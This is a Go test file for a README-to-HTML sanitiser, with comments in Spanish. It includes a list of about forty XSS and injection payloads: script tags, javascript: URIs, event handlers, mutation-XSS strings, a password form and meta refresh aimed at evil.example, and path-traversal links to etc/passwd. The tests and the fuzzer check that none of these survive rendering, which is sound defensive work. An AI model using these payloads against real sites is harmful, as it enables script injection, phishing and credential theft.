package md

import (
	"regexp"
	"slices"
	"strings"
	"testing"

	"golang.org/x/net/html"
	"golang.org/x/net/html/atom"
)

var readmeOpts = HTMLOptions{Dir: "docs", FileBase: "/e/p/archivo/@3", RawBase: "/e/p/crudo/@3"}

func testProxy(u string) string { return "/img?u=" + u }

func render(t *testing.T, src string) string {
	t.Helper()
	SetImageProxy(testProxy)
	out, err := RenderReadme([]byte(src), readmeOpts)
	if err != nil {
		t.Fatal(err)
	}
	return out
}

// assertSafe recorre el resultado como lo haría un navegador: nada que ejecute código ni escape del contenedor.
func assertSafe(t *testing.T, src, out string) {
	t.Helper()
	bad := map[string]bool{"script": true, "style": true, "iframe": true, "object": true, "embed": true, "form": true, "meta": true, "base": true, "link": true, "template": true, "noscript": true, "button": true, "textarea": true}
	nodes, err := html.ParseFragment(strings.NewReader(out), &html.Node{Type: html.ElementNode, Data: "div", DataAtom: atom.Div})
	if err != nil {
		t.Fatalf("salida ilegible: %v", err)
	}
	var walk func(*html.Node)
	walk = func(n *html.Node) {
		if n.Type == html.ElementNode {
			// El único MathML que puede salir es el de las fórmulas (formulas.go): con su texto alternativo y sin
			// elementos fuera de la lista.
			if n.Namespace == "math" && (!mathElements[n.Data] || (n.Data == "math" && !slices.ContainsFunc(n.Attr, func(a html.Attribute) bool { return a.Key == "alttext" }))) {
				t.Errorf("MathML no permitido <%s> en la salida de %q: %s", n.Data, src, out)
			}
			if bad[n.Data] {
				t.Errorf("elemento <%s> en la salida de %q: %s", n.Data, src, out)
			}
			for _, a := range n.Attr {
				k, v := strings.ToLower(a.Key), strings.ToLower(strings.TrimSpace(a.Val))
				if strings.HasPrefix(k, "on") || k == "style" || k == "srcdoc" || k == "formaction" || k == "action" || k == "xmlns" {
					t.Errorf("atributo %s=%q en la salida de %q", k, v, src)
				}
				if (k == "href" || k == "src" || k == "poster" || k == "srcset") && !regexp.MustCompile(`^(https?:|mailto:|/|#|\?)`).MatchString(v) && v != "" {
					t.Errorf("dirección rara %s=%q en la salida de %q", k, v, src)
				}
				if k == "id" && !strings.HasPrefix(v, "u-") {
					t.Errorf("id sin prefijo %q en la salida de %q", v, src)
				}
			}
		}
		for c := n.FirstChild; c != nil; c = c.NextSibling {
			walk(c)
		}
	}
	for _, n := range nodes {
		walk(n)
	}
}

var attacks = []string{
	`<script>alert(1)</script>`,
	`<SCRIPT SRC=https://evil.example/x.js></SCRIPT>`,
	`<img src=x onerror=alert(1)>`,
	`<img src="x" OnLoad="alert(1)">`,
	`<a href="javascript:alert(1)">x</a>`,
	`<a href="  JaVaScRiPt:alert(1)">x</a>`,
	"<a href=\"java\tscript:alert(1)\">x</a>",
	`<a href="&#106;avascript:alert(1)">x</a>`,
	`<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>`,
	`<a href="vbscript:msgbox(1)">x</a>`,
	`<img src="data:image/svg+xml,<svg onload=alert(1)>">`,
	`<svg><script>alert(1)</script></svg>`,
	`<svg onload=alert(1)><a xlink:href="javascript:alert(1)">x</a></svg>`,
	`<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>`,
	`<iframe src="https://evil.example"></iframe>`,
	`<object data="x.swf"></object><embed src=x>`,
	`<form action="https://evil.example"><input name=password type=password><button>Entrar</button></form>`,
	`<input type="text" value="x" autofocus onfocus=alert(1)>`,
	`<meta http-equiv="refresh" content="0;url=https://evil.example">`,
	`<base href="https://evil.example/">`,
	`<link rel=stylesheet href=//evil.example/a.css>`,
	`<style>body{display:none}</style>`,
	`<div style="position:fixed;inset:0;background:url(//evil.example)">x</div>`,
	`<div id="cambio-vivo"><a name="location" id="location">x</a></div>`,
	`<img name="getElementById"><img id="createElement">`,
	`<div class="btn btn-primario caja flash vivo-aviso">falsa interfaz</div>`,
	`<img srcset="javascript:alert(1) 1x, https://ok.example/a.png 2x" src="a.png">`,
	`<picture><source srcset="data:image/png;base64,AAA 1x" media="all and (x)"><img src="a.png"></picture>`,
	`<video src="https://evil.example/v.mp4" autoplay onplay=alert(1)></video>`,
	`<video><source src="//evil.example/v.mp4" type="video/mp4"></video>`,
	`<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>`,
	`<template><script>alert(1)</script></template>`,
	`<!--><script>alert(1)</script>-->`,
	`<!-- --!><script>alert(1)</script> -->`,
	`<xmp><script>alert(1)</script></xmp>`,
	`<textarea></textarea><script>alert(1)</script>`,
	"<div><p>sin cerrar<table><tr><td>",
	`</div></div></div><script>alert(1)</script>`,
	`<details ontoggle=alert(1) open><summary>x</summary></details>`,
	`<p data-hx-get="/x" hx-post="/y" hx-on:load="alert(1)" data-island="diff" data-vivo-sse="/z">x</p>`,
	`[x](javascript:alert(1)) ![y](javascript:alert(2))`,
	`<a href="//evil.example/x">x</a>`,
	`<a href="..%2f..%2f..%2fetc/passwd">x</a> <img src="../../../../etc/passwd">`,
}

func TestSanitizeAttacks(t *testing.T) {
	for _, src := range attacks {
		assertSafe(t, src, render(t, src))
	}
}

// El markdown de un README normal sale como siempre: rutas del proyecto, proxy, ids con prefijo, notas, tablas y casillas.
func TestReadmeKeepsWhatMarkdownUses(t *testing.T) {
	out := render(t, `![Logo](logo.png)

[Empezar](docs/empezar.md) · [Fuera](https://example.org) · [Malo](ftp://example.org) <ftp://otro.example>

![insignia](https://img.shields.io/badge/a-b-green)

## Título

[ir](#titulo) y nota[^1].

| a | b |
|---|---|
| 1 | 2 |

- [x] hecho

[^1]: pie
`)
	checkHas(t, out, []string{
		`src="/e/p/crudo/@3/docs/logo.png"`, `href="/e/p/archivo/@3/docs/docs/empezar.md"`, `rel="noopener noreferrer nofollow ugc" href="https://example.org"`,
		`src="/img?u=https://img.shields.io/badge/a-b-green"`, `id="u-titulo"`, `href="#u-titulo"`, `href="#u-fn:1"`, `id="u-fn:1"`,
		`<table tabindex="0">`, `type="checkbox"`, "Malo", "ftp://otro.example",
	}, []string{`href="ftp:`, `href=""`})
	assertSafe(t, "readme", out)
}

func TestSanitizeAlertsAndCodeSurvive(t *testing.T) {
	out := render(t, "> [!NOTE]\n> ojo\n\n```go\nfunc a() {}\n```\n")
	for _, want := range []string{`class="alerta alerta-nota"`, `<svg class="i"`, `<use href="`, `language-go`, `<span class="`} {
		if !strings.Contains(out, want) {
			t.Errorf("falta %q en %s", want, out)
		}
	}
}

func TestNoProxyDropsExternalImages(t *testing.T) {
	SetImageProxy(nil)
	defer SetImageProxy(testProxy)
	out, _ := RenderReadme([]byte("![a](https://example.org/a.png) texto"), readmeOpts)
	if strings.Contains(out, "<img") {
		t.Errorf("sin proxy no hay imagen externa: %s", out)
	}
}

func FuzzSanitize(f *testing.F) {
	for _, a := range attacks {
		f.Add(a)
	}
	for _, a := range []string{"$x_1$", "$$\n\\frac{a}{b}\n$$", "```math\n\\text{<b>}\n```", "<math>\n\n$\\text{</math>}$", "<table>$a<b$</table>"} {
		f.Add(a)
	}
	SetImageProxy(testProxy)
	f.Fuzz(func(t *testing.T, src string) {
		out, err := RenderReadme([]byte(src), readmeOpts)
		if err != nil {
			t.Skip()
		}
		assertSafe(t, src, out)
	})
}

func TestSanitizeKeepsEmojiName(t *testing.T) {
	out := render(t, "Listo :tada:")
	if !strings.Contains(out, `role="img"`) || !strings.Contains(out, "aria-label=") {
		t.Errorf("el emoji pierde su nombre: %s", out)
	}
}

func TestPictureFollowsJighubTheme(t *testing.T) {
	sys := `<source media="(prefers-color-scheme: dark)" data-esquema="dark">`
	if ForTheme(sys, "") != sys || ForTheme(sys, "sistema") != sys {
		t.Fatal("en sistema no se toca: decide el navegador")
	}
	for theme, want := range map[string]string{"oscuro": "all", "claro": "not all"} {
		if out := ForTheme(sys, theme); !strings.Contains(out, `media="`+want+`" data-esquema="dark"`) {
			t.Errorf("%s: %s", theme, out)
		}
	}
}
